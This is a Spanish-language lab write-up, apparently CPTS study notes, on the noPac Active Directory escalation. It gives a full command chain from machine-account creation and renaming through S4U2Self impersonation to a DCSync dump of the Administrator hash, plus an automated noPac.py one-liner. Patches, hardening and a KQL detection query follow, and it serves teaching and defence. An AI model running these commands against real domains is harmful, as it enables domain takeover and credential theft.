---
titulo: "noPac (CVE-2021-42278 y CVE-2021-42287): de usuario del dominio a Domain Admin"
tipo: técnica
certificacion: CPTS
area: Active Directory
fase: Escalada de privilegios
fecha: 2026-12-02
actualizado: 2026-12-03
resumen: "Cómo un usuario sin privilegios llega a Domain Admin con noPac (CVE-2021-42278 y CVE-2021-42287): por qué funciona, explotación manual, detección y defensa."
tags: [Active Directory, Kerberos, Escalada de privilegios, DCSync]
---


**noPac**, también conocida como **sAMAccountName spoofing**, es la combinación de dos vulnerabilidades de **Active Directory**: **CVE-2021-42278** y **CVE-2021-42287**. Afecta a los controladores de dominio (AD DS) de cualquier versión de **Windows Server** que no tengan instalados los parches de seguridad de **Microsoft** de noviembre de 2021.
 
Con ella, cualquier usuario del dominio, sin privilegios, consigue un ticket de servicio para el controlador de dominio a nombre de cualquier usuario, incluido **Administrator**. Es decir, el dominio entero.

## Las dos vulnerabilidades
 
- **CVE-2021-42278**: Active Directory no comprobaba que el `sAMAccountName` de una cuenta de equipo terminara en `$`, así que se podía poner a una cuenta de equipo el nombre del DC sin el `$`.
- **CVE-2021-42287**: cuando el KDC no encuentra la cuenta que aparece en un TGT, reintenta la búsqueda añadiendo `$` al nombre. Y como el TGT no guardaba quién lo había pedido, nada impedía que esa cuenta fuera otra.

Juntas, hacen que el KDC confunda una cuenta de equipo creada por nosotros con el propio DC.


## Explicación técnica

La precondición para explotarla es tener una cuenta del dominio y poder escribir en el atributo **sAMAccountName** de una cuenta de equipo. Lo más sencillo es aprovechar el *MAQ* (**MachineAccountQuota**), una capacidad legítima que determina cuántas cuentas de equipo puede unir al dominio un usuario sin privilegios, con una contraseña elegida por él mismo. Por defecto son 10, y lo marca el atributo **ms-DS-MachineAccountQuota** del dominio.
 
Una vez creada la cuenta de equipo, hay que vaciar sus *SPN* (**Service Principal Name**): si no, al renombrarla el DC intenta actualizar los SPN al nombre nuevo (`HOST/DC01`…), que ya son del DC real, y el cambio falla. Después escribimos en el **sAMAccountName** el nombre del DC, sin el símbolo del dólar (`$`) que identifica a las cuentas de equipo. Con ese nombre (DC01, por ejemplo) y la contraseña que le pusimos a la cuenta, pedimos un TGT al KDC y obtenemos un TGT para el cliente DC01 (sin dólar). Hasta aquí todo es un comportamiento esperado y legítimo: una cuenta llamada DC01, sin dólar, no supone ningún riesgo.

Sin embargo, al devolver a la cuenta su nombre original, ya no queda en el dominio ninguna cuenta llamada DC01. En ese momento se lanza el S4U2Self: con el TGT obtenido antes, se pide un ticket de servicio "para uno mismo", pero en nombre de un usuario privilegiado como Administrator. Aquí entran en juego las dos identidades del ticket: el servicio destino lo determina el TGT (que dice DC01), mientras que el usuario suplantado lo indicamos nosotros (Administrator). Como DC01 ya no existe, el KDC reintenta la búsqueda añadiendo `$`, resuelve DC01$ y da por hecho que el S4U2Self lo pide el propio DC. El resultado es un ticket a nombre de Administrator, con su PAC (Domain Admins), cifrado con la clave de la cuenta DC01$, y por eso lo aceptan los servicios del DC.
 
El KDC no detecta el engaño porque, antes del parche, el TGT no incluía el SID del solicitante original, es decir, nada comprobaba que la cuenta detrás del TGT siguiera siendo la misma tras el renombrado. El parche añade ese dato al PAC (PAC_REQUESTOR) y lo valida al emitir el ticket de servicio.

## Comprobación previa
 
Antes de nada, conviene confirmar que el DC es vulnerable y que el usuario puede crear cuentas de equipo:
 
```bash
nxc smb 10.10.10.10 -u usuario -p 'contraseña' -M nopac
nxc ldap 10.10.10.10 -u usuario -p 'contraseña' -M maq
```


## Explotación manual

En los comandos uso nombres genéricos: el dominio es `dominio.local`, el DC es `DC01` (`10.10.10.10`) y `usuario` es la cuenta sin privilegios. Las capturas son del laboratorio en el que lo practiqué, donde el DC se llama `ACADEMY-EA-DC01`; la contraseña y los hashes están tapados.

1. Crear la cuenta de equipo (el MAQ)

```bash
impacket-addcomputer 'dominio.local/usuario:contraseña' -method SAMR -computer-name 'ATTACK01$' -computer-pass 'Str0ngPass!' -dc-ip 10.10.10.10
```

![Creación de la cuenta de equipo ATTACK01$](./images/noPac1.png)

Confirmamos la creación de la cuenta de equipo ATTACK01$

![Verificación de la creación de la cuenta de equipo](./images/noPac2.png)

2. Vaciar los SPN

```bash
bloodyAD --host 10.10.10.10 -d dominio.local -u usuario -p 'contraseña' set object 'ATTACK01$' servicePrincipalName
```

![Vaciado de los SPN](./images/noPac3.png)

3. Renombrar ATTACK01$ con el nombre del DC, sin el `$`

Tiene que ser exactamente el `sAMAccountName` del DC sin el `$`: en el ejemplo, `DC01`; en la captura, `ACADEMY-EA-DC01`.

```bash
bloodyAD --host 10.10.10.10 -d dominio.local -u usuario -p 'contraseña' set object 'ATTACK01$' sAMAccountName -v 'DC01'
```

![Cambio del nombre de la cuenta de equipo al del DC](./images/noPac8.png)

4. Solicitar un TGT con la cuenta de equipo, que ahora se llama DC01

```bash
impacket-getTGT 'dominio.local/DC01:Str0ngPass!' -dc-ip 10.10.10.10
```

El TGT se guarda en `DC01.ccache`.

5. Volver a poner el nombre de la cuenta de equipo a ATTACK01$

```bash
bloodyAD --host 10.10.10.10 -d dominio.local -u usuario -p 'contraseña' set object 'DC01' sAMAccountName -v 'ATTACK01$'
```

6. Realizamos un S4U2Self: pedimos un "autoticket" en nombre de Administrator

Con `-altservice` cambiamos el servicio del ticket a `cifs/DC01.dominio.local`: como está cifrado con la clave de DC01$, vale para cualquier servicio del DC.

```bash
export KRB5CCNAME=DC01.ccache
impacket-getST -self -impersonate Administrator -altservice cifs/DC01.dominio.local -k -no-pass -dc-ip 10.10.10.10 'dominio.local/DC01'
```

![Solicitamos el autoticket como Administrator y obtenemos un ticket de servicio para el DC](./images/noPac9.png)

7. Verificamos que el ticket funciona con un DCSync que devuelve el hash de Administrator

```bash
# El nombre exacto del .ccache lo indica getST al guardarlo
export KRB5CCNAME=Administrator@cifs_DC01.dominio.local@DOMINIO.LOCAL.ccache
impacket-secretsdump -k -no-pass -just-dc-user 'DOMINIO/Administrator' DC01.dominio.local
```

![Verificación de la explotación de noPac con un DCSync](./images/noPac10.png)

## Errores típicos

- **`KRB_AP_ERR_SKEW(Clock skew too great)`**: la hora de tu máquina y la del DC se diferencian en más de 5 minutos, y Kerberos no lo acepta. Sincronízala con `sudo ntpdate 10.10.10.10`.
- **`Name or service not known`** al usar `-k`: con Kerberos hay que atacar al DC por su nombre, así que `DC01.dominio.local` tiene que resolver. Añádelo a `/etc/hosts` si hace falta.
- **El S4U2Self no encuentra la cuenta**: el nombre del paso 3 no es exactamente el `sAMAccountName` del DC sin el `$`, así que el KDC busca `NOMBRE$` y no da con nada. Me pasó en el laboratorio: renombré la cuenta a `DC01` cuando el DC se llamaba `ACADEMY-EA-DC01`.
- **`KDC_ERR_TGT_REVOKED(TGT has been revoked)`**: el DC está parcheado ([KB5008380](https://support.microsoft.com/help/5008380)). El KDC comprueba que la cuenta que pidió el TGT sigue siendo la misma y rechaza el ticket.
- **`ERROR_DS_NAME_ERROR_NOT_UNIQUE: Name translation: Input name mapped to more than one output name`** en secretsdump: hay más de una cuenta con ese nombre (por ejemplo, en otro dominio del bosque). Pon delante el dominio NetBIOS, `DOMINIO/Administrator`, como en la captura.

## Limpieza
 
Al terminar, borramos la cuenta de equipo. Con el usuario que la creó normalmente no se puede, pero con el hash de Administrator sí:
 
```bash
impacket-addcomputer 'dominio.local/Administrator' -hashes ':<hash NT>' -computer-name 'ATTACK01$' -delete -dc-ip 10.10.10.10
```

## Vía automática
 
[noPac](https://github.com/Ridter/noPac) hace todo el proceso de una vez:
 
```bash
python3 noPac.py 'dominio.local/usuario:contraseña' -dc-ip 10.10.10.10 -dc-host DC01 -shell --impersonate administrator -use-ldap
```

## Defensa y detección
 
- **Parches**: [KB5008102](https://support.microsoft.com/help/5008102) (CVE-2021-42278) y [KB5008380](https://support.microsoft.com/help/5008380) (CVE-2021-42287), de noviembre de 2021.
- **MachineAccountQuota a 0**, y que solo unan equipos al dominio las cuentas con ese permiso delegado.
- **Eventos a vigilar en el DC**: 4741 (se crea una cuenta de equipo), 4742 (se modifica) y 4781 (se cambia el nombre de una cuenta), sobre todo si el nombre nuevo coincide con el de un DC sin el `$`.

Una cuenta de equipo que pasa a llamarse sin el `$` no tiene ninguna explicación legítima: es justo el paso 3. En Microsoft Sentinel, por ejemplo:

```kql
SecurityEvent
| where EventID == 4781
| where OldTargetUserName endswith "$" and not(NewTargetUserName endswith "$")
| project TimeGenerated, Computer, SubjectAccount, OldTargetUserName, NewTargetUserName
```

En cualquier otro SIEM, la condición es la misma: un evento 4781 en el que el nombre antiguo acaba en `$` y el nuevo no.

## Referencias

- Microsoft Security Response Center: avisos de [CVE-2021-42278](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-42278) y [CVE-2021-42287](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-42287).
- Microsoft: [KB5008102: cambios de bastionado del SAM de Active Directory (CVE-2021-42278)](https://support.microsoft.com/help/5008102).
- Microsoft: [KB5008380: actualizaciones de autenticación (CVE-2021-42287)](https://support.microsoft.com/help/5008380).
- Charlie Clark (exploitph): [CVE-2021-42287/CVE-2021-42278 Weaponisation](https://exploit.ph/cve-2021-42287-cve-2021-42278-weaponisation.html), donde explica cómo explotar las dos juntas. Las vulnerabilidades las descubrió Andrew Bartlett, de Catalyst IT.
- The Hacker Recipes: [sAMAccountName spoofing](https://www.thehacker.recipes/ad/movement/kerberos/principal-confusion/samaccountname-spoofing).
- [Ridter/noPac](https://github.com/Ridter/noPac): la herramienta de la vía automática.
- HTB Academy: módulo [Active Directory Enumeration & Attacks](https://academy.hackthebox.com/course/preview/active-directory-enumeration--attacks), donde lo practiqué.
